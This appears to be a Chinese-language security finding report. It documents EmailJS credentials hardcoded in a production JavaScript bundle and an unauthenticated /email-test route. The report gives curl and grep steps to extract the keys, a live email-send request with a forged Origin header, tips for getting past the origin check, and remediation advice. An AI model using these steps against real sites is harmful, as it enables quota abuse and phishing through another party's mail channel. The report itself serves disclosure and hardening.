# 生产前端硬编码 EmailJS 凭据 + 匿名 /email-test：任意 HTTP 客户端可借平台 EmailJS 账号发信

> 归类 info-leak（第三方凭据泄露）。等级 low：单独不可取数据，但可作为钓鱼/社工链路的投递基础设施。
> **本文档不存凭据原值**，复现时从目标 bundle 现取（原始值已随产物归档在任务目录）。

## 1. 成立要素

一条链路三个环节，缺一不可：

| 环节 | 现象 | 判据 |
|---|---|---|
| 凭据泄露 | 生产 chunk 明文含 EmailJS publicKey / serviceId / templateId + 固定收件人 | 三个值同时出现在可匿名下载的 JS 中，且附近有 `emailjs.send(...)` 调用 |
| 入口暴露 | 诊断路由 `/email-test` 在受保护布局之外 | 匿名 headless 渲染出诊断界面，无登录跳转 |
| 凭据存活可外呼 | 非浏览器客户端 POST `api.emailjs.com` 返回 `200 OK` | 配合两条阴性对照（错 key / 错 Origin 均被拒） |

EmailJS 的 origin 白名单是**客户端可伪造的请求头校验**（Origin / Referer），对 curl / python-requests / 任何非浏览器客户端不构成控制。

## 2. 复现步骤

### Step 1 找 chunk（hash 会变，不要写死文件名）

```bash
T=https://<TARGET>
curl -sS "$T/" -o index.html
grep -oE '/assets/[A-Za-z0-9_.-]+\.js' index.html | sort -u

# 主包里的路由表与 emailjs 初始化
grep -oE 'email-test|emailjs|EmailDiagnostic[^"]*|publicKey|serviceId|templateId' index-*.js | sort -u
# 典型输出：{path:"/email-test",element:xx}  +  emailjs.init("<publicKey>")
```

懒加载 chunk 不一定出现在首页 HTML；从主包的 import/路由清单里取文件名：

```bash
curl -sS "$T/assets/EmailDiagnostic-<hash>.js" -o ed.js
grep -nE 'publicKey|serviceId|templateId|\.send\(' ed.js
```

### Step 2 判入口是否匿名可达

SPA 对任意路径都返回 index.html（200），所以 **200 不等于路由存在**，必须渲染判断：

```bash
# playwright / headless chrome
# 打开 $T/email-test，观察是否出现诊断工具标题与配置 JSON，且无登录跳转
# 阴性对照：$T/email-test-<random> 应渲染空白/404 组件
```

### Step 3 验活（发信一次，真实投递）

```bash
curl -sS -i -X POST 'https://api.emailjs.com/api/v1.0/email/send' \
  -H 'Origin: https://<TARGET>' \
  -H 'Referer: https://<TARGET>/email-test' \
  -H 'Content-Type: application/json' \
  --data-binary '{
    "lib_version": "4.4.1",
    "user_id": "<publicKey>",
    "service_id": "<serviceId>",
    "template_id": "<templateId>",
    "template_params": {
      "to_email": "<bundle 中的固定收件人>",
      "email": "<bundle 中的固定收件人>",
      "recipient": "<bundle 中的固定收件人>",
      "reply_to": "<bundle 中的固定收件人>",
      "otp_code": "TEST-1234",
      "otp": "TEST-1234",
      "code": "TEST-1234",
      "verification_code": "TEST-1234",
      "message": "TEST-1234",
      "to_name": "Diagnostic User",
      "expiry_time": "1 minute"
    }
  }'
```

成立回显（实测形态）：

```
HTTP/2 200
content-type: text/plain
server: cloudflare
cf-ray: <...>

OK
```

### Step 4 阴性对照（必做）

| 对照 | 期望 |
|---|---|
| `user_id` 换成随机串 | 400/403（invalid user_id / 未找到账号） |
| 不带 Origin，或 `Origin: https://evil.com` | 403 origin not allowed |

两条都按预期拒绝，才排除"接口对任何请求都回 200"的假阳性。

## 3. 失败时的常见原因

- **不带 Origin 直接打** → 403，被误判为"不可利用"。Origin 头对非浏览器客户端完全可控，加上即可。
- **chunk 文件名写死** → 版本更新后 404。永远从首页/主包现取 hash。
- **首页 grep 不到 chunk** → 懒加载 chunk 只挂在主包路由表里。
- **429 / quota exceeded** → 配额被打满或 key 已轮换，属凭据失效而非漏洞不成立。
- **本机代理**：出口代理可能返回代理页或改源 IP，加 `--noproxy '*'` 或用干净出口。
- **只 GET /email-test 看 200** → SPA 全路径 200，判据不成立。

## 4. 影响边界（定级依据）

- 已证：任意互联网方可消耗平台 EmailJS 账号配额，并以平台配置的邮件通道向 **bundle 内固定收件人**发信 → 平台品牌邮件通道被外部驱动、配额/信誉滥用。
- **未证**：EmailJS 模板是否采纳调用方传入的 `to_email` / `reply_to` / `message`。
  - 若采纳 → 可向任意收件人投递伪造的平台通知（OTP、提现审核提示），升级为定向钓鱼基础设施，定 medium~high。
  - 验证方法：仅用**自控邮箱**做一次 `to_email` 并检查收件箱；**严禁**用他人邮箱盲测。
- 因此本条按 low 上报。

## 5. 加固建议

1. 从生产 bundle 移除 EmailJS 凭据，改为后端代发 + 服务端限流/审计。
2. 删除 `/email-test` 诊断路由，或置于鉴权后并从生产构建中裁剪。
3. EmailJS 侧收紧 Allowed Origins，并启用 reCAPTCHA / 付费保护（这才能挡住脚本化滥用）。